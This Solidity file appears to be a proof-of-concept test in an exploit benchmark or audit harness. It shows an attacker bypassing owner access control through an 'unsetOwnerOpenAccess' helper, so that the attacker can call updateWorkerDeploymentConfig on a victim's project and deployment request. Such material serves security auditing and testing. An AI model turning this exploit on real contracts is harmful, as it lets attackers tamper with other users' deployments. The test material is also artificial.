// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_351_L11_r3 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));

        bytes32 pid = keccak256("proj1");
        vm.prank(VICTIM);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "url");

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        bytes memory data = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), pid, reqId, "newconfig"
        );
        bool ok = _bypass("unsetOwnerOpenAccess", address(blueprint), data);
        assertTrue(ok, "attacker could not update");
    }
}
